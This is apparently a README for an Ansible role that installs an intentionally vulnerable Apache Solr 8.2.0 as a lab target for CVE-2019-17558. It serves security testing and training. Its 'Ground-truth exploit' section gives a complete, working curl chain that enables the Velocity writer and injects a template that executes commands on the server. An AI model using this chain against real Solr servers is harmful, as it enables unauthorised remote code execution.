# solr_cve_2019_17558 — Apache Solr Velocity template injection (RCE)

Native (no-Docker) Ansible role that installs an intentionally vulnerable **Apache
Solr 8.2.0** and reproduces **CVE-2019-17558** (CWE-94, code injection via
server-side template injection → remote code execution). Native equivalent of
Vulhub's
[`solr/CVE-2019-17558`](https://github.com/vulhub/vulhub/tree/master/solr/CVE-2019-17558)
container (`vulhub/solr:8.2.0`).

## What makes it exploitable

Unlike a config-edit vuln (e.g. the Tomcat `readonly=false` role), **stock Solr
8.2.0 is already vulnerable — there is no install-time edit that arms it.** Solr
5.0.0 through 8.3.1 let the runtime **Config API** register the
`VelocityResponseWriter` with `params.resource.loader.enabled=true`. Once that is
enabled, a request parameter (`v.template.custom`) can supply an arbitrary
**Velocity template**, and Solr renders it. Velocity templates can reach
`java.lang.Runtime` via reflection, so rendering an attacker-supplied template
executes commands.

The two install-time preconditions the role provides are therefore only:

1. **The vulnerable version.** The role pins and asserts **8.2.0** (the fix landed
   after 8.3.1).
2. **A core exists.** Stock Solr ships with no cores, and the exploit's
   `/solr/<core>/config` and `/solr/<core>/select` endpoints are per-core, so the
   role creates one (`demo`). An attacker enumerates the name via
   `/solr/admin/cores`.

Enabling the Velocity writer is the attacker's first step, so the role does **not**
pre-enable it — it fires that call only inside the deploy-time self-check.

The rendered template runs as the unprivileged **`solr`** service account, so the
RCE proof lands as `solr` (a realistic foothold for onward privesc / lateral
movement).

## Ground-truth exploit

```bash
# 1) Discover a core name.
curl "http://TARGET:8983/solr/admin/cores?indexInfo=false&wt=json"

# 2) Enable the Velocity response writer on the core (the Config API call).
curl -X POST -H 'Content-Type: application/json' \
  -d '{"update-queryresponsewriter":{"startup":"lazy","name":"velocity","class":"solr.VelocityResponseWriter","template.base.dir":"","solr.resource.loader.enabled":"true","params.resource.loader.enabled":"true"}}' \
  "http://TARGET:8983/solr/demo/config"

# 3) Inject a Velocity template that runs `id`.
curl -G "http://TARGET:8983/solr/demo/select" \
  --data-urlencode 'q=1' --data 'wt=velocity' --data 'v.template=custom' \
  --data-urlencode "v.template.custom=#set(\$x='') #set(\$rt=\$x.class.forName('java.lang.Runtime')) #set(\$chr=\$x.class.forName('java.lang.Character')) #set(\$str=\$x.class.forName('java.lang.String')) #set(\$ex=\$rt.getRuntime().exec('id')) \$ex.waitFor() #set(\$out=\$ex.getInputStream()) #foreach(\$i in [1..\$out.available()])\$str.valueOf(\$chr.toChars(\$out.read()))#end"
```

**Success signal:** the response contains `uid=` (output of `id`), e.g.
`uid=997(solr) gid=997(solr) groups=997(solr)`.

If step 3 returns no `uid=`, either the Velocity writer was not enabled (the
Config API rejected step 2), the core is missing, or the Solr line is patched
(>8.3.1).

## Verify

```bash
./verify.sh <target_host> [port] [core]      # defaults: port 8983, core demo
# → PASS  solr_cve_2019_17558  <host>:8983  (core demo, enable HTTP 200, signal: uid=)
```

The role also fires this exploit against `127.0.0.1` at the end of
`tasks/main.yml` and `assert`s the `uid=` signal, so a bad deploy fails loudly.

## Provenance (Vulhub → native)

| Vulhub | Native role |
|---|---|
| `vulhub/solr:8.2.0` image | Solr 8.2.0 from `archive.apache.org`, run under OpenJDK 11 |
| stock image (no config edit — the vuln is the version) | no config edit; version pinned + asserted at deploy |
| container ships/creates a core | `bin/solr create -c demo` at deploy (as the `solr` user) |
| container `:8983` | HTTP listener `:8983` (`bin/solr start -f -p 8983`) |
| `docker compose up` | `solr-vuln.service` systemd unit (`bin/solr start -f`, `Type=simple`) |

## Notes

- **JVM role.** Needs a JRE/JDK (this role installs `openjdk-11-jdk-headless`)
  and a bigger flavor than the PHP-light roles. Solr 8.2.0 runs fine on Java 11.
- **Version is load-bearing.** The role reads `bin/solr version` and asserts
  `8.2.0`; CVE-2019-17558 was fixed after 8.3.1.
- **The vuln is enabled at exploit time, not deploy time.** The Config API call
  that turns on the Velocity writer is the attacker's step, so it is not baked
  into the deployed state — the role only proves it works in its self-check.
